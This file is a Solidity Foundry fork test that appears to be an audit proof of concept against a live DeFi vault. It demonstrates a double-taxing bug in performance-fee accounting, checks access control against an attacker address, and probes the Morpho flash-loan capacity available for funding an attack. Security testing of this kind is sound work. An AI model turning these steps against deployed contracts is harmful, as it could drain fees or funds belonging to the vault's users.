// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function decimals() external view returns (uint8);
}
interface IManifoldCoreX {
    function owner() external view returns (address);
    function contributedUSD() external view returns (uint256);
    function withdrawnUSD() external view returns (uint256);
    function taxedUSD() external view returns (uint256);
    function perfFeeBps() external view returns (uint16);
    function getDust(uint256 pid, address token) external view returns (uint256);
    function totalDust(address token) external view returns (uint256);
    function feeOwed(address token) external view returns (uint256);
    function withdrawInKind(uint256 tokenId, address to) external;
    function pullTokens(uint256 pid, address token, uint256 amount, address to) external;
}
interface IMorphoX {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

contract Ex111ForkTest is Test {
    address constant VAULT = 0xb3a6416e1d673547c8eBBeA4803B39078632cdf1;
    address constant OWNER = 0x9a7246bf2E1D6C4ad00F4aE254019Be96d7AD5CD;
    address constant TREASURY = 0x8680f51Da765288EA163Cd971f0D535A41e37851;
    address constant USDG = 0x5fc5360D0400a0Fd4f2af552ADD042D716F1d168;
    address constant TSLA = 0x322F0929c4625eD5bAd873c95208D54E1c003b2d;
    address constant CBBTC = 0xCEC185eB182c47d1bA1EFc84e6959e18cd620Be4;
    address constant FEED_CBBTC = 0x0009cD492adf8167f9eEBf1293556A673530a21a;
    address constant MORPHO = 0x9D53d5E3bd5E8d4Cbfa6DB1ca238AEA02E651010;
    uint256 constant POS_USDG_CBBTC = 45390070681907544705798634345584236663832922327846428769598871014996647829615;
    uint256 constant POS_TSLA_USDG = 16726928503200667340439964850612601229495994348455323303349334417680795678242;
    uint256 constant SLOT_CONTRIBUTED = 28;

    IManifoldCoreX vault;

    function setUp() public {
        string memory url = vm.envString("FORK_URL");
        uint256 blk = vm.envUint("FORK_BLOCK");
        vm.createSelectFork(url, blk);
        vault = IManifoldCoreX(VAULT);
    }

    function _feedAnswer() internal view returns (int256 ans) {
        (bool ok, bytes memory ret) = FEED_CBBTC.staticcall(abi.encodeWithSignature("latestRoundData()"));
        require(ok && ret.length >= 160, "feed");
        (, ans,,,) = abi.decode(ret, (uint80, int256, uint256, uint256, uint80));
    }

    function test_live_b3a_underwater_no_fee_charged_today() public {
        uint256 w0 = vault.withdrawnUSD();
        uint256 t0 = vault.taxedUSD();
        uint256 c0 = vault.contributedUSD();
        uint256 treasury0 = IERC20X(CBBTC).balanceOf(TREASURY);
        vm.prank(OWNER);
        vault.withdrawInKind(POS_USDG_CBBTC, OWNER);
        uint256 w1 = vault.withdrawnUSD();
        uint256 t1 = vault.taxedUSD();
        uint256 treasury1 = IERC20X(CBBTC).balanceOf(TREASURY);
        emit log_named_uint("live_withdrawn_delta", w1 - w0);
        emit log_named_uint("live_taxed_delta", t1 - t0);
        emit log_named_uint("live_contributed", c0);
        emit log_named_uint("live_treasury_cbbtc_delta", treasury1 - treasury0);
        assertEq(t1, t0, "live underwater should charge zero profit fee");
        assertEq(treasury1, treasury0, "live underwater should transfer zero fee");
        assertLe(w1, c0, "live position value does not make withdrawn exceed contribution");
    }

    function test_feefDust_double_tax_bug_at_fresh_pin() public {
        uint256 w0 = vault.withdrawnUSD();
        uint256 t0 = vault.taxedUSD();
        uint256 c0 = vault.contributedUSD();
        uint256 snap = vm.snapshotState();

        // 1) Measure current position USD value on unmodified live state (no profit => no fee).
        vm.prank(OWNER);
        vault.withdrawInKind(POS_USDG_CBBTC, OWNER);
        uint256 posValue = vault.withdrawnUSD() - w0;
        assertEq(vault.taxedUSD(), t0, "no fee on underwater live state");
        vm.revertToState(snap);
        assertEq(vault.withdrawnUSD(), w0);
        assertEq(vault.taxedUSD(), t0);

        // 2) Model a profitable vault state (documented PoC model change): exactly $8 unrealised profit.
        uint256 targetProfit = 8e18;
        uint256 newC = w0 + posValue - targetProfit;
        vm.store(VAULT, bytes32(SLOT_CONTRIBUTED), bytes32(newC));
        assertEq(vault.contributedUSD(), newC);

        uint256 treasuryBefore = IERC20X(CBBTC).balanceOf(TREASURY);
        vm.prank(OWNER);
        vault.withdrawInKind(POS_USDG_CBBTC, OWNER);
        uint256 w1 = vault.withdrawnUSD();
        uint256 t1 = vault.taxedUSD();
        uint256 treasuryAfter = IERC20X(CBBTC).balanceOf(TREASURY);
        uint256 feeRaw = treasuryAfter - treasuryBefore;
        uint256 feed = uint256(_feedAnswer());
        uint256 feeUsd = feeRaw * feed * 1e18 / 1e16; // tok 8dec, feed 8dec -> USD18
        uint256 feeTarget = targetProfit * 2000 / 10000; // 20% * $8 = $1.6
        emit log_named_uint("posValueUsd_1e18", posValue);
        emit log_named_uint("feeRawCBBTC", feeRaw);
        emit log_named_uint("feePaidUsd_1e18", feeUsd);
        emit log_named_uint("withdrawn_delta", w1 - w0);
        emit log_named_uint("taxed_delta", t1 - t0);
        assertEq(w1 - w0, posValue + feeTarget, "withdrawnUSD includes collected fee");
        assertEq(t1 - t0, targetProfit + feeTarget, "taxedUSD inflated by newProfit + feeUSD");
        assertApproxEqAbs(feeUsd, feeTarget, 1e15);

        // 3) Next outbound transfer undercharges 20% of the already-paid fee leg (~$0.32).
        uint256 dustNow = vault.getDust(0, CBBTC);
        assertGt(dustNow, 0, "dust needed for second outbound");
        uint256 treasuryBefore2 = IERC20X(CBBTC).balanceOf(TREASURY);
        vm.prank(OWNER);
        vault.pullTokens(0, CBBTC, dustNow, OWNER);
        uint256 fee2Raw = IERC20X(CBBTC).balanceOf(TREASURY) - treasuryBefore2;
        uint256 dustUsd = dustNow * feed * 1e18 / 1e16;
        uint256 fee2Usd = fee2Raw * feed * 1e18 / 1e16;
        uint256 undercharge = feeUsd * 2000 / 10000;
        emit log_named_uint("second_withdraw_dustUsd", dustUsd);
        emit log_named_uint("second_feeUsd", fee2Usd);
        emit log_named_uint("underchargeOnFeeLegUsd", undercharge);
        assertApproxEqAbs(fee2Usd, dustUsd * 2000 / 10000, 1e15);
        assertApproxEqAbs(undercharge, 320000000000000000, 1e15);
    }

    function test_non_owner_cannot_call_owner_surfaces() public {
        address attacker = address(0xBEEF);
        vm.startPrank(attacker);
        (bool ok1,) = VAULT.call(abi.encodeWithSignature("withdrawInKind(uint256,address)", POS_USDG_CBBTC, attacker));
        (bool ok2,) = VAULT.call(abi.encodeWithSignature("pullTokens(uint256,address,uint256,address)", 0, CBBTC, 1, attacker));
        (bool ok3,) = VAULT.call(abi.encodeWithSignature("sweep(address,address)", CBBTC, attacker));
        vm.stopPrank();
        assertFalse(ok1, "withdrawInKind owner-gated");
        assertFalse(ok2, "pullTokens owner-gated");
        assertFalse(ok3, "sweep owner-gated");
    }

    function onMorphoFlashLoan(uint256 assets, bytes calldata data) external {
        address token = abi.decode(data, (address));
        IERC20X(token).approve(msg.sender, assets);
    }

    function test_morpho_flashloan_1000_usdg_zero_fee() public {
        uint256 before = IERC20X(USDG).balanceOf(address(this));
        IMorphoX(MORPHO).flashLoan(USDG, 1_000e6, abi.encode(USDG));
        assertEq(IERC20X(USDG).balanceOf(address(this)), before);
        emit log_named_uint("morpho_flash_1000usdg_repaid", 1_000e6);
        bool ok;
        try IMorphoX(MORPHO).flashLoan(USDG, 100_000_000e6, abi.encode(USDG)) { ok = true; } catch { ok = false; }
        assertFalse(ok, "borrow above Morpho USDG balance must revert");
        emit log_named_uint("morpho_flash_100M_usdg_possible", ok ? 1 : 0);
    }
}
